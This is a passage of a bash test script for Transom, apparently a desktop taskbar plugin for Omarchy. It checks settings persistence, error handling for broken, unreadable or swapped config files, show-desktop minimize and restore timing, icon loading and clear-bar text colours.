check "Enter on auto-hide saves it" "$(file .bar.autohide)" "true"
wt cursor locked >/dev/null; wt activate >/dev/null; sleep 0.4
check "Enter on Lock saves it" "$(file .bar.locked)" "true"

# Omarchy's top bar toggled off: the taskbar hides with it by default; the
# "Hide with the top bar" switch off keeps it up (Transom as the only bar).
check "the top bar toggled off: the taskbar hides with it" "$(wt topBar true)" "true"
wt cursor withTopBar >/dev/null; wt activate >/dev/null; sleep 0.4
check "Hide with the top bar off: saved, and the taskbar stays up" "$(file .bar.hideWithTopBar),$(st .hidden)" "false,false"
wt cursor withTopBar >/dev/null; wt activate >/dev/null; sleep 0.4
check "...on again: back to the default, hidden with the top bar" "$(file .bar.hideWithTopBar),$(st .hidden)" "null,true"
wt topBar false >/dev/null
check "...and shown when the top bar is" "$(st .hidden)" "false"

wt cursor shown >/dev/null; wt activate >/dev/null; sleep 0.4
check "Show the taskbar off: hidden and saved" "$(st .shown),$(file .bar.visible)" "false,false"
check "...the bar menu button is gone while hidden" "$(st '.keys | index("menu")')" "null"
wt cursor topBarIcon >/dev/null; wt activate >/dev/null; sleep 0.4
check "hiding the icon shows the taskbar in the same save" "$(st .iconShown),$(st .shown),$(file .bar.topBarIcon),$(file .bar.visible)" "false,true,false,null"
check "...and the widget is invisible and takes no room (R2-L11)" "$(st .width),$(wt visibleIcon)" "0,false"
check "hiding the taskbar is refused while the icon is hidden" "$(wt hideBar | cut -c1-10)" "not hidden"
wt cursor topBarIcon >/dev/null; wt activate >/dev/null; sleep 0.4
check "the icon comes back" "$(st .iconShown),$(file .bar.topBarIcon)" "true,null"

jq '.bar.visible = false | .bar.topBarIcon = false' "$home/.config/omarchy/transom.json" > "$dir/t.tmp" && mv "$dir/t.tmp" "$home/.config/omarchy/transom.json"; sleep 0.6
check "a file edited to hide both: the taskbar still shows (no way back otherwise)" "$(st .iconShown),$(st .shown)" "false,true"
jq 'del(.bar.visible) | del(.bar.topBarIcon)' "$home/.config/omarchy/transom.json" > "$dir/t.tmp" && mv "$dir/t.tmp" "$home/.config/omarchy/transom.json"; sleep 0.6

wt cursor maxIcons >/dev/null; wt move 1 0 >/dev/null; wt move 1 0 >/dev/null; wt move -1 0 >/dev/null; sleep 0.1
check "l and h on the slider wait for the key to stop (nothing written yet)" "$(file '.right[] | select(.id == "tray") | .maxIcons')" "null"
sleep 0.5
check "...then save once: one icon more" "$(file '.right[] | select(.id == "tray") | .maxIcons'),$(grep -c 'setting tray maxIcons' "$dir/log.txt")" "7,1"
wt maxIcons 3 >/dev/null; sleep 0.4
check "the slider saves its value" "$(file '.right[] | select(.id == "tray") | .maxIcons')" "3"

wt cursor activeClick >/dev/null; wt activate >/dev/null; sleep 0.4
check "Click active to minimize: on by default, off when switched" "$(file '.center[] | select(.id == "tasks") | .activeClick')" '"nothing"'
wt cursor activeClick >/dev/null; wt activate >/dev/null; sleep 0.4
wt cursor tasks >/dev/null; wt activate >/dev/null; sleep 0.4
check "Taskbar buttons off hides its rows" "$(st '.keys | map(select(. == "combine" or . == "windows")) | length'),$(file '.center[] | select(.id == "tasks") | .enabled')" "0,false"
wt cursor tasks >/dev/null; wt activate >/dev/null; sleep 0.4
check "...and back on" "$(st '.keys | map(select(. == "combine" or . == "windows")) | length')" "2"

check "the warning shows on an install Omarchy lists only on the bar" "$(st .warn)" "true"
jq '.plugins = [{ "id": "io.github.cwilliams5.transom" }]' "$home/.config/omarchy/shell.json" > "$dir/s.tmp" && mv "$dir/s.tmp" "$home/.config/omarchy/shell.json"; sleep 0.6
check "...and not once Transom is in the plugins list" "$(st .warn)" "false"

wt hideBar >/dev/null; sleep 0.3
check "hidden again, with the widget on the bar" "$(st .shown)" "false"
wt widget false >/dev/null; wt layout false >/dev/null; sleep 0.3
check "the widget gone: it uncounts itself, but counts as there for a second (a rebuild)" "$(st .copies),$(st .onBar),$(st .shown)" "0,true,false"
sleep 1.3
check "...then the taskbar shows, and nothing is written (R2-L7)" "$(st .onBar),$(st .shown),$(file .bar.visible)" "false,true,false"
wt widget true >/dev/null; sleep 0.3; wt widget false >/dev/null; sleep 0.3; wt widget true >/dev/null; sleep 0.3
check "a quick rebuild (gone and back within a second) keeps it on the bar" "$(st .copies),$(st .onBar)" "1,true"
wt layout true >/dev/null; sleep 0.4
check "the widget back: hidden again, as it was left" "$(st .copies),$(st .shown)" "1,false"
wt showBar >/dev/null; sleep 0.4

# The dropdown's choice rows follow the setting after a pick (R2-M3).
wt pick combine always >/dev/null; sleep 0.4
check "a pick in the dropdown is saved" "$(file '.center[] | select(.id == "tasks") | .combine')" '"always"'
ipc transom set tasks '{"combine": "never"}' >/dev/null; sleep 0.4
check "...and a change from elsewhere shows in the row afterwards" "$(wt dropdownValue combine)" "never"

# The slider: a burst of releases (a touchpad flick) saves once (R2-L8).
before=$(grep -c 'setting tray maxIcons' "$dir/log.txt")
for n in 4 5 6 7 8; do wt queueMaxIcons $n >/dev/null; done; sleep 0.6
check "a burst on the slider saves once" "$(( $(grep -c 'setting tray maxIcons' "$dir/log.txt") - before )),$(file '.right[] | select(.id == "tray") | .maxIcons')" "1,8"
check "an empty widget id is refused, not saved" "$(ipc transom set '' '{}' | cut -c1-9)" "not saved"

# A change the file watcher misses (a symlinked file replaced) isn't saved over (R2-M1).
cfgfile="$home/.config/omarchy/transom.json"
cp "$cfgfile" "$dir/target.json"; rm "$cfgfile"; ln -s "$dir/target.json" "$cfgfile"; sleep 0.6
rm "$cfgfile"; jq '._marker = "kept"' "$dir/target.json" > "$cfgfile"; sleep 0.6
wt cursor locked >/dev/null; wt activate >/dev/null; sleep 0.5
check "a symlink replaced by a plain file the watcher missed: the click keeps what's there" "$(file ._marker)" '"kept"'
check "...and isn't applied to it (it was made against the other file), which is said" "$(file .bar.locked),$(st '.problem | test("another file now")')" "true,true"
wt cursor locked >/dev/null; wt activate >/dev/null; sleep 0.5
check "...the next click is" "$(file .bar.locked),$(st .problem)" "false,"

# Five changes in one tick: every one is saved (writes in the background
# made the next save read the old file and drop the one before, R4-M1).
cp "$cfgfile" "$dir/before-five.json"
wt fiveSaves >/dev/null; sleep 0.5
check "five changes in one tick are all saved" "$(file '[.bar.locked, .bar.autohide, .bar.pointerToWindow, .bar.hideWithTopBar, .bar.iconTint]')" '[true,true,true,false,"text"]'
cp "$dir/before-five.json" "$cfgfile"; sleep 0.6

# In-place saves (an editor truncating first): no notification (R2-L2).
before=$(grep -c '^notify-send' "$dir/calls.txt" 2>/dev/null || true)
text=$(cat "$cfgfile"); : > "$cfgfile"; sleep 0.15; printf '%s\n' "$text" > "$cfgfile"; sleep 1
check "an in-place save doesn't notify" "$(( $(grep -c '^notify-send' "$dir/calls.txt" 2>/dev/null || true) - before ))" "0"

# A failed save: rolled back, and said until a save works (R2-L1). Only the
# folder is made read-only (Quickshell writes through a temporary file
# there): the file itself stays untouched, as on a disk gone read-only, so
# nothing makes Quickshell read it again by chance (R5-L1).
wt hideBar >/dev/null; sleep 0.4
chmod 555 "$home/.config/omarchy"
said=$(wt showBar); sleep 0.5
check "the taskbar shown while saving fails: shown, and says it wasn't saved" "$said,$(st .shown),$(file .bar.visible),$(st '.problem | test("couldn.t be saved")')" "shown (saving),true,false,true"
wt cursor autohide >/dev/null; wt activate >/dev/null; sleep 0.6
check "a save that fails rolls back and says so" "$(st '.problem | test("couldn.t be saved")'),$(file .bar.autohide),$(st .autohide)" "true,true,true"
sleep 0.6
check "...and keeps saying so" "$(st '.problem | test("couldn.t be saved")')" "true"
chmod 755 "$home/.config/omarchy"
wt cursor autohide >/dev/null; wt activate >/dev/null; sleep 0.6
check "...until a save works: the same change tried again is written (R5-L1), and the taskbar shown meanwhile with it" "$(st .problem),$(file .bar.autohide),$(file .bar.visible)" ",false,null"
wt showBar >/dev/null; sleep 0.3

# A typo in transom.json: shown, and nothing saved over it (R1-H4).
printf '{ "bar": { "locked": true, }, "right": [] }\n' > "$home/.config/omarchy/transom.json"; sleep 0.6
check "a broken file is reported" "$(st '.problem | test("valid JSON")')" "true"
cp "$home/.config/omarchy/transom.json" "$dir/broken.json"
wt cursor autohide >/dev/null; wt activate >/dev/null; wt cursor shown >/dev/null; wt activate >/dev/null; wt maxIcons 2 >/dev/null; sleep 0.5
check "...and clicks save nothing over it" "$(cmp -s "$dir/broken.json" "$home/.config/omarchy/transom.json" && echo same)" "same"
sleep 0.4
check "...one notification says so" "$(grep -c "^notify-send.*isn't valid JSON" "$dir/calls.txt" 2>/dev/null)" "1"
wt hideBar >/dev/null; sleep 0.3
check "...hiding is refused while it's broken, and says so" "$(wt hideBar | cut -c1-10)" "not hidden"
wt pick combine always >/dev/null; sleep 0.4
check "...a pick that couldn't be saved snaps back to the setting" "$(wt dropdownValue combine)" "never"
printf '{ "bar": { "locked": true }, "_note": "kept", "center": [{ "id": "tasks" }], "right": [{ "id": "tray" }] }\n' > "$home/.config/omarchy/transom.json"; sleep 0.6
check "fixed: the problem clears" "$(st .problem)" ""
wt cursor autohide >/dev/null; wt activate >/dev/null; sleep 0.5
check "...saving works again, and keeps keys Transom doesn't know" "$(file .bar.autohide),$(file ._note)" 'true,"kept"'
printf '{ "bar": { "visible": false }, "center": [{ "id": "tasks" }], "right": [{ "id": "tray" }] }\n' > "$home/.config/omarchy/transom.json"; sleep 0.6
check "hidden in a good file" "$(st .shown)" "false"
printf '{ "bar": { "visible": false, }, "right": [] }\n' > "$home/.config/omarchy/transom.json"; sleep 1
check "the same JSON error a second time notifies again (R2-L1)" "$(grep -c "^notify-send.*isn't valid JSON" "$dir/calls.txt")" "2"
check "while broken, Show the taskbar still works, in memory (R2-L3)" "$(wt showBar | cut -c1-22),$(sleep 0.8; st .shown)" "shown, but not saved: ,true"
# ...and stays shown when the broken file can still be partly read and says
# hidden (an entry without an id): the refusal's fresh read must not undo it.
printf '{ "bar": { "visible": false }, "center": [{ "id": "tasks" }], "right": [{ "id": "tray" }] }\n' > "$home/.config/omarchy/transom.json"; sleep 0.6
printf '{ "bar": { "visible": false }, "center": [{ "id": "tasks" }, { "enabled": false }], "right": [{ "id": "tray" }] }\n' > "$home/.config/omarchy/transom.json"; sleep 0.8
hidden_now=$(st .shown)
said=$(wt showBar | cut -c1-22); sleep 0.8
check "...and when the file can be partly read and says hidden, it stays shown" "$hidden_now,$said,$(st .shown)" "false,shown, but not saved: ,true"
printf '{ "right": { "id": "tray" } }\n' > "$home/.config/omarchy/transom.json"; sleep 0.6
check "a section that isn't a list is a problem too" "$(st '.problem | test("must be a list")')" "true"

# Show desktop: a second click while the first one's windows are going down
# waits until they're down and their tags are read back, then brings them
# back (it minimized again, or restored nothing, before).
win() { # address workspace-id workspace-name tags focus-order
  printf '{"address":"%s","workspace":{"id":%s,"name":"%s"},"lastIpcObject":{"tags":%s,"mapped":true,"focusHistoryID":%s}}' "$@"
}
windows() { printf '[%s]' "$(IFS=,; echo "$*")" | base64 -w0; }
open2=$(windows "$(win 0xa 2 2 '[]' 1)" "$(win 0xb 2 2 '[]' 0)")
half=$(windows "$(win 0xa -98 special:minimized '[]' 1)" "$(win 0xb 2 2 '[]' 0)")
stale=$(windows "$(win 0xa -98 special:minimized '[]' 1)" "$(win 0xb -98 special:minimized '[]' 0)")
tag='["omarchy-minimized-from-2"]'
down=$(windows "$(win 0xa -98 special:minimized "$tag" 1)" "$(win 0xb -98 special:minimized "$tag" 0)")
sdst() { wt sdState | jq -c "$1"; }
# Each scenario starts once the last one's chains have ended: a chain still
# running would turn the next scenario's clicks into queued ones.
sdreset() { for _ in $(seq 50); do [ "$(sdst .busy)" = false ] && break; sleep 0.1; done; wt sdReset "$@" >/dev/null; }
until_t() { sleep "$(awk -v t0="$1" -v at="$2" -v now="$(date +%s.%N)" 'BEGIN { d = t0 + at - now; print (d > 0 ? d : 0) }')"; }

# The chain takes 1 s, then 1 s for the tags; they arrive at 1.5 s.
sdreset "sleep 1" 5000 1000; wt sdWindows "$open2" >/dev/null
t0=$(date +%s.%N); wt sdClick >/dev/null
first=$(sdst '[.minimizes, .busy]')
wt sdWindows "$half" >/dev/null; wt sdClick >/dev/null
second=$(sdst '[.minimizes, .queued]')
wt sdWindows "$stale" >/dev/null
until_t "$t0" 1.5; wt sdWindows "$down" >/dev/null
until_t "$t0" 2.6
check "show desktop: a click minimizes the workspace's windows, the active one last" "$first" '[["0xa,0xb"],true]'
check "...a second click while they go down waits: no second minimize" "$second" '[["0xa,0xb"],true]'
check "...and once they're down and tagged, brings them all back" "$(sdst '[.restores, .busy, .queued]')" '[["2:0xa,0xb"],false,false]'
wt sdAnswer true >/dev/null; wt sdWindows "$open2" >/dev/null; sleep 0.6
check "...and lets go of them once Hyprland answered the restore and they're back" "$(sdst .record)" '[]'
# Answered, but one window didn't come back (Hyprland refused its move):
# it stays recorded, so the next click tries it again.
sdreset "sleep 0.2" 5000 200; wt sdWindows "$open2" >/dev/null
wt sdClick >/dev/null; sleep 0.8; wt sdWindows "$down" >/dev/null
wt sdClick >/dev/null; wt sdAnswer true >/dev/null
wt sdWindows "$(windows "$(win 0xa 2 2 '[]' 1)" "$(win 0xb -98 special:minimized "$tag" 0)")" >/dev/null; sleep 0.6
check "...but one Hyprland didn't bring back stays in the record: the next click tries it again" "$(sdst .record)" '["0xb"]'

sdreset "sleep 0.2" 5000 200; wt sdWindows "$open2" >/dev/null
wt sdClick >/dev/null; sleep 0.8; wt sdWindows "$stale" >/dev/null; wt sdClick >/dev/null
wt sdWindows "$down" >/dev/null; wt sdClick >/dev/null
check "...a click that finds nothing to bring back (tags not read yet) keeps the record" "$(sdst .restores)" '["2:","2:0xa,0xb"]'
# A restore Hyprland didn't take (a stall past its deadline): the record
# keeps the windows, so the next click brings them back (#17056; with the
# taskbar buttons off, it's their only way back).
sdreset "sleep 0.2" 5000 200; wt sdWindows "$open2" >/dev/null
wt sdClick >/dev/null; sleep 0.8; wt sdWindows "$down" >/dev/null
wt sdClick >/dev/null; wt sdAnswer false >/dev/null; wt sdClick >/dev/null; sleep 0.2
check "...a restore Hyprland didn't take keeps the record: the next click tries again" "$(sdst '[.restores, .record]')" '[["2:0xa,0xb","2:0xa,0xb"],["0xa","0xb"]]'
# A restore's answer that comes after a later click minimized the windows
# again leaves that click's record alone (it's their way back now).
sdreset "sleep 0.2" 5000 200; wt sdWindows "$open2" >/dev/null
wt sdClick >/dev/null; sleep 0.8; wt sdWindows "$down" >/dev/null
wt sdClick >/dev/null; wt sdWindows "$open2" >/dev/null; wt sdClick >/dev/null; sleep 0.8
wt sdAnswer true >/dev/null; sleep 0.6
check "...a restore's late answer doesn't undo a later click's record (once its judging has run)" "$(sdst '[.minimizes, .record]')" '[["0xa,0xb","0xa,0xb"],["0xa","0xb"]]'
# The answer lets go of the workspace the restore was for, even when the
# screen shows another one by then.
sdreset "sleep 0.2" 5000 200; wt sdWindows "$open2" >/dev/null
wt sdClick >/dev/null; sleep 0.8; wt sdWindows "$down" >/dev/null
wt sdClick >/dev/null; wt sdWorkspace 3 >/dev/null; wt sdAnswer true >/dev/null; wt sdWindows "$open2" >/dev/null; sleep 0.6; wt sdWorkspace 2 >/dev/null
check "...and lets go of the restore's own workspace, whichever shows by then" "$(sdst .record)" '[]'
# Restores on two workspaces within a moment: each lets go of its own
# windows (one pending judging per workspace, not one in all).
sdreset "sleep 0.2" 5000 200
both=$(windows "$(win 0xa 2 2 '[]' 1)" "$(win 0xb 2 2 '[]' 0)" "$(win 0xc 3 3 '[]' 2)")
tag3='["omarchy-minimized-from-3"]'
bothdown=$(windows "$(win 0xa -98 special:minimized "$tag" 1)" "$(win 0xb -98 special:minimized "$tag" 0)" "$(win 0xc -98 special:minimized "$tag3" 2)")
wt sdWindows "$both" >/dev/null; wt sdClick >/dev/null; sleep 0.8; wt sdWorkspace 3 >/dev/null; wt sdClick >/dev/null; sleep 0.8
wt sdWindows "$bothdown" >/dev/null; wt sdWorkspace 2 >/dev/null; wt sdClick >/dev/null; wt sdWorkspace 3 >/dev/null; wt sdClick >/dev/null
wt sdAnswer true >/dev/null; wt sdWindows "$both" >/dev/null; sleep 0.6
three=$(sdst .record); wt sdWorkspace 2 >/dev/null
check "...two restores on two workspaces within a moment: each lets go of its own" "$three,$(sdst .record)" "[],[]"
# A restore on one workspace, then a minimize on another within the moment
# its judging waits: the minimize doesn't concern the first workspace's
# record, which lets go of its windows all the same.
sdreset "sleep 0.2" 5000 200
wt sdWindows "$both" >/dev/null; wt sdClick >/dev/null; sleep 0.8
wt sdWindows "$(windows "$(win 0xa -98 special:minimized "$tag" 1)" "$(win 0xb -98 special:minimized "$tag" 0)" "$(win 0xc 3 3 '[]' 2)")" >/dev/null
wt sdClick >/dev/null; wt sdAnswer true >/dev/null; wt sdWorkspace 3 >/dev/null; wt sdClick >/dev/null
wt sdWindows "$(windows "$(win 0xa 2 2 '[]' 1)" "$(win 0xb 2 2 '[]' 0)" "$(win 0xc -98 special:minimized "$tag3" 2)")" >/dev/null; sleep 0.8
wt sdWorkspace 2 >/dev/null
check "...a minimize on another workspace while a restore waits to be judged doesn't keep the restored windows recorded" "$(sdst .record)" "[]"
# Something opened between two clicks: the second minimizes it and keeps the
# first click's windows, so the next brings all of them back (with the
# taskbar buttons off, show desktop is their only way back).
sdreset "sleep 0.2" 5000 200; wt sdWindows "$open2" >/dev/null
wt sdClick >/dev/null; sleep 0.8
wt sdWindows "$(windows "$(win 0xa -98 special:minimized "$tag" 1)" "$(win 0xb -98 special:minimized "$tag" 2)" "$(win 0xc 2 2 '[]' 0)")" >/dev/null
wt sdClick >/dev/null; sleep 0.8
wt sdWindows "$(windows "$(win 0xa -98 special:minimized "$tag" 1)" "$(win 0xb -98 special:minimized "$tag" 2)" "$(win 0xc -98 special:minimized "$tag" 0)")" >/dev/null
wt sdClick >/dev/null; sleep 0.3
check "...something opened between clicks: the next brings all of them back" "$(sdst '[.minimizes, .restores]')" '[["0xa,0xb","0xc"],["2:0xa,0xb,0xc"]]'
sdreset "sleep 0.5" 5000 300; wt sdWindows "$open2" >/dev/null
wt sdClick >/dev/null; wt sdClick >/dev/null; wt sdClick >/dev/null; sleep 1.2
check "...a third click takes the queued one back" "$(sdst '[.minimizes, .restores, .queued]')" '[["0xa,0xb"],[],false]'
sdreset "sleep 0.5" 5000 300; wt sdWindows "$open2" >/dev/null
wt sdClick >/dev/null; wt sdClick >/dev/null; wt sdWorkspace 3 >/dev/null; sleep 1.2
check "...a queued click is dropped when the workspace changed meanwhile" "$(sdst '[.restores, .queued, .busy]')" '[[],false,false]'
sdreset "sleep 0.5" 5000 300
wt sdWindows "$(windows "$(win 0xa 2 2 '[]' 1)" "$(win 0xb 2 2 '[]' 0)" "$(win 0xc 3 3 '[]' 2)")" >/dev/null
wt sdClick >/dev/null; wt sdClick >/dev/null; wt sdWorkspace 3 >/dev/null; wt sdClick >/dev/null; sleep 1.2
check "...a click on another workspace meanwhile (one was queued here) runs there once the first is done" "$(sdst .minimizes)" '["0xa,0xb","0xc"]'
# The chain's child stands in for a hung hyprctl: the deadline must stop it
# too, not only the shell running the chain.
sdreset "sleep 5.4321; true" 800 300; wt sdWindows "$open2" >/dev/null
wt sdClick >/dev/null; started=$(sdst '[.minimizes, .busy]'); wt sdClick >/dev/null; sleep 1.5
check "...a chain past its deadline is stopped and the queued click dropped (rule 20)" "$started,$(sdst '[.restores, .queued, .busy]')" '[["0xa,0xb"],true],[[],false,false]'
# A chain that ignores the polite stop is killed a second later (timeout's
# exit 137): the queued click is dropped all the same.
sdreset "trap '' TERM; sleep 2.7; true" 800 300; wt sdWindows "$open2" >/dev/null
wt sdClick >/dev/null; wt sdClick >/dev/null; sleep 2.6
check "...a chain killed past its deadline drops the queued click too" "$(sdst '[.minimizes, .restores, .queued, .busy]')" '[["0xa,0xb"],[],false,false]'
# Anchored: only the sleep itself, not a shell whose command line names it.
check "...everything it started stopped too" "$(pgrep -f '^sleep 5[.]4321$' | wc -l)" "0"

# A settings file that's there but can't be read is a problem, not "no
# file yet": nothing is saved over it, and it's read again once it can be.
# Write-only (200), so a save that took it for missing could write over it.
printf '{ "bar": { "locked": true }, "center": [{ "id": "tasks" }], "right": [{ "id": "tray" }] }\n' > "$home/.config/omarchy/transom.json"; sleep 0.6
cp "$home/.config/omarchy/transom.json" "$dir/unreadable.json"; chmod 200 "$dir/unreadable.json"
mv "$dir/unreadable.json" "$home/.config/omarchy/transom.json"
# Read once more a moment later before it counts (a read under load).
waitst '.problem | test("couldn.t be read")' true
check "an unreadable settings file is a problem (after one more try)" "$(st '.problem | test("couldn.t be read")')" "true"
wt cursor autohide >/dev/null; wt activate >/dev/null; sleep 0.5
chmod 644 "$home/.config/omarchy/transom.json"
check "...and a click saves nothing over it" "$(file .bar)" '{"locked":true}'
wt cursor autohide >/dev/null; wt activate >/dev/null; sleep 0.5
check "readable again: the next click reads it and saves on top" "$(st .problem),$(file '[.bar.locked, .bar.autohide]')" ',[true,true]'

# The save path decides from its own read of the file, at the moment of
# saving: a broken file the watcher never saw (a symlink replaced by one)
# is still never written over, and with no file at all a change starts from
# the defaults.
cp "$cfgfile" "$dir/target2.json"; rm "$cfgfile"; ln -s "$dir/target2.json" "$cfgfile"; sleep 0.6
rm "$cfgfile"; printf '{ "bar": { "locked": tr' > "$cfgfile"; sleep 0.6
ipc transom set bar '{"locked": false}' >/dev/null; sleep 0.5
check "a broken file the watcher never saw: a change writes nothing, and says why" "$(cat "$cfgfile"),$(st '.problem | test("JSON")')" '{ "bar": { "locked": tr,true'
rm "$cfgfile"; sleep 0.6
ipc transom set bar '{"autohide": true}' >/dev/null; sleep 0.4
check "no file at all: a change creates it from the defaults, with the change" "$(st .problem),$(file '[.bar.autohide, (.center | map(.id) | join(",")), (.right | map(.id) | join(","))]')" ',[true,"tasks","tray,showdesktop"]'
check "...and freezes no default into it (a default changed later still applies)" "$(file '[(.bar | keys), (.center[0] | keys), (.right[0] | keys)]')" '[["autohide"],["id"],["id"]]'

# The slider's wheel: a sideways swipe does nothing, small touchpad steps add
# up to one notch before they count, and the change is saved once.
was=$(file '.right[] | select(.id == "tray") | .maxIcons // 6'); sleep 0.4
check "the wheel on the slider: sideways does nothing" "$(wt wheel 0)" "0"
steps=""; for i in 1 2 3 4 5 6 7; do steps+=$(wt wheel 15); done; steps+=$(wt wheel 15)
check "...touchpad steps count once they add up to a notch" "$steps" "00000001"
sleep 0.6
check "...and the change is saved once the wheel stops" "$(file '.right[] | select(.id == "tray") | .maxIcons')" "$((was + 1))"
check "a menu card goes back to the top (on opening, or a page turned)" "$(wt menuTop)" "200,0"

# A menu taller than the room above the bar scrolls inside that room; one
# that fits is its own height (a long bar menu ran off a short screen).
check "a menu card taller than its room is the room's height, and scrolls" "$(wt menuCard 300 | jq -c '[.height, .scrolls, .full > 900]')" '[300,true,true]'
check "...one that fits is its own height" "$(wt menuCard 2000 | jq -c '[.height == .full, .scrolls]')" '[true,false]'
check "...and with no room known (0), never limited" "$(wt menuCard 0 | jq -c '[.height == .full, .scrolls]')" '[true,false]'

# Icons: a theme icon (image://, Quickshell's icon provider) loads
# synchronously, on the main thread; asynchronous, the provider ran on Qt's
# loader thread, raced the main thread in Qt's unlocked icon cache, and the
# whole shell crashed as windows opened. Files load in the background. The
# first load of each picture is the one checked: a cached one is ready at
# once either way. (The tinted copy loads the plain Image's picture at the
# same size, so one of the two comes from the cache: for it, the flag is
# what counts.)
b64() { printf '%s' "$1" | base64 -w0; }
check "an app's theme icon loads at once, on the main thread" \
  "$(wt icon "$(b64 '["transom-test"]')" color | jq -c '[.images[0].status, .images[0].async, .current]')" '[1,false,"image://icon/transom-test"]'
check "...a name the theme doesn't have is left out, so the next one shows" \
  "$(wt icon "$(b64 '["transom-test-missing","transom-test"]')" color | jq -c '[.candidates, .images[0].status]')" '[1,1]'
check "...its tinted copy (mono, themed) is set to load on the main thread too" \
  "$(wt icon "$(b64 '["transom-test2"]')" mono | jq -c '[.images[1].status, .images[1].async]')" '[1,false]'
check "a tray app's icon from its own folder (?path=) loads, on the main thread" \
  "$(wt icon "$(b64 "[\"image://icon/transom-tray-only?path=$dir/icons/tray\"]")" color | jq -c '[.images[0].status, .images[0].async]')" '[1,false]'
check "an icon file loads in the background" \
  "$(wt icon "$(b64 "[\"$dir/icons/file1.png\"]")" color | jq -c '[.images[0].status, .images[0].async]')" '[2,true]'
sleep 0.4
check "...and shows" "$(wt iconState | jq -c '.images[0].status')" "1"
check "...its tinted copy too" "$(wt icon "$(b64 "[\"$dir/icons/file3.png\"]")" themed | jq -c '.images[1].async')" "true"
wt icon "$(b64 "[\"$dir/icons/none.png\",\"transom-test\"]")" color >/dev/null; sleep 0.4
check "a file that fails gives way to the next icon" "$(wt iconState | jq -c '[.current, .images[0].status]')" '["image://icon/transom-test",1]'
said=$(wt icon "$(b64 '["image://transom-none/x","transom-test"]')" color | jq -c '.images[0].status'); sleep 0.3
check "an image:// that fails as it loads (synchronously) gives way to the next too" "$said,$(wt iconState | jq -c '[.current, .images[0].status]')" '3,["image://icon/transom-test",1]'
wt iconSwap "$(b64 '["image://transom-none/y","transom-test"]')" "$(b64 '["transom-test2","transom-test"]')" >/dev/null; sleep 0.3
check "...but not past a new list's first icon, if the list changed meanwhile" "$(wt iconState | jq -r .current)" "image://icon/transom-test2"
check "a menu row's theme icon loads at once, on the main thread" "$(wt rowIcon image://icon/transom-test | jq -c '.[0] | [.status, .async]')" '[1,false]'
check "...its icon file in the background" "$(wt rowIcon "file://$dir/icons/file2.png" | jq -c '.[0] | [.status, .async]')" '[2,true]'
check "an app icon's shades follow what's behind it: light on a dark backdrop, dark on a light one" "$(wt iconDark black),$(wt iconDark white)" "true,false"
check "no icon came out as Quickshell's 'missing' picture" "$(grep -c 'Could not load icon' "$dir/log.txt")" "0"

# The clear bar (Look.js): with Omarchy's background "none", Transom asks
# omarchy-bar-text-color which theme color reads on the wallpaper strip under
# the bottom bar, as Omarchy's clear top bar asks about its own; opaque, it
# never asks. As on Omarchy's bar, what's drawn on the bar takes the answer
# (barForeground) while cards and hosted widgets' panels keep the theme's
# text color (foreground).
btcs() { { wc -l < "$dir/btc.log"; } 2>/dev/null || echo 0; }
wallpaper() { ln -nsf "$home/.local/state/omarchy/current/theme/backgrounds/$1.png" "$home/.local/state/omarchy/current/background"; }
check "an opaque bar never asks about the wallpaper" "$(btcs),$(st .mist),$(st '.barFg == .themeText'),$(st '.inverse == .themeBg')" "0,false,true,true"
printf '#123456' > "$dir/btc"; wt look none >/dev/null; waitst .barFg "#123456"
check "a clear bar's own text takes the color the helper says reads best on the strip under it" "$(st .barFg),$(st .mist)" "#123456,false"
check "...asked about the strip under the bottom bar, with the theme's bar text and background colors, and the picture as the file it checked" \
  "$(tail -n 1 "$dir/btc.log"),$(cat "$dir/btcino")" "$(st .helperArgs) --background /dev/fd/3,$(stat -L -c %i "$home/.local/state/omarchy/current/background")"
check "...with ImageMagick's width, height and area limits set" "$(cat "$dir/btcenv")" "16384 16384 128MP"
# The wallpaper replaced right after the checks (a video saved over a still
# of the same name, say): the helper is handed the file that was checked,
# never the new one.
bgfile=$(readlink -e "$home/.local/state/omarchy/current/background"); ino0=$(stat -c %i "$bgfile"); echo "$bgfile" > "$dir/btcswap"
asked=$(btcs); wt look "" >/dev/null; sleep 0.2; wt look none >/dev/null
for _ in $(seq 40); do [ "$(btcs)" -gt "$asked" ] && break; sleep 0.2; done; sleep 0.3
check "the wallpaper replaced after the checks: the helper is handed the file checked, never the new one" \
  "$(cat "$dir/btcino"),$([ "$(stat -c %i "$bgfile")" != "$ino0" ] && echo replaced)" "$ino0,replaced"
# A pipe as the wallpaper (the link re-pointed at one) is never opened:
# nothing asked, and the next wallpaper is asked about at once (an open
# would wait out the deadline first).
mkfifo "$dir/pipe.png"; ln -nsf "$dir/pipe.png" "$home/.local/state/omarchy/current/background"; asked=$(btcs); sleep 1.2
check "a pipe as the wallpaper: never opened, nothing asked" "$(( $(btcs) - asked ))" "0"
wallpaper 1; for _ in $(seq 25); do [ "$(btcs)" -gt "$asked" ] && break; sleep 0.1; done
check "...and the next wallpaper is asked about at once" "$(( $(btcs) - asked ))" "1"
check "...while cards and hosted widgets' panels keep the theme's text color" \
  "$(st '[.fg == .themeText, .apiFg == .themeText, .apiBarFg]' | tr -d ' \n')" '[true,true,"#123456"]'
check "...as do icons on a card (the tray's flyout), while the bar's own take the answer" "$(wt tint mono true),$(wt tint mono false)" "$(st .themeText),#123456"
check "...and hosted widgets get the theme's bar color as the bar's background, as Omarchy gives them" "$(st '.apiBg == .themeBg')" "true"
printf '%s' "$(st .contrastHex)" > "$dir/btc"; wt look "" >/dev/null; sleep 0.2; wt look none >/dev/null; waitst .barFg "$(st .contrastHex)"
check "...and on a patch of the bar's text color (a count bubble), the other theme color" "$(st '.inverse == .themeText')" "true"
printf 'mist' > "$dir/btc"; wt look "" >/dev/null; sleep 0.2; wt look none >/dev/null; waitst .mist true
check "...or keeps the theme's text color, with the mist behind it" "$(st .mist),$(st '.barFg == .themeText')" "true,true"
wt look glassy >/dev/null; sleep 0.3
check "...and no mist on a bar that isn't clear" "$(st .mist)" "false"
# Leaving a clear bar within the ask's 300 ms: nothing is asked, and no
# answer reaches a bar that isn't clear.
asked=$(btcs); wt look none >/dev/null; sleep 0.1; wt look glassy >/dev/null; sleep 1.5
check "a quick trip through a clear bar asks nothing, and the bar keeps the theme's text color" "$(( $(btcs) - asked )),$(st .mist),$(st '.barFg == .themeText')" "0,false,true"
head -c 5000 /dev/zero | tr '\0' x > "$dir/btc"; asked=$(btcs); wt look none >/dev/null
for _ in $(seq 40); do [ "$(btcs)" -gt "$asked" ] && break; sleep 0.2; done; sleep 0.4
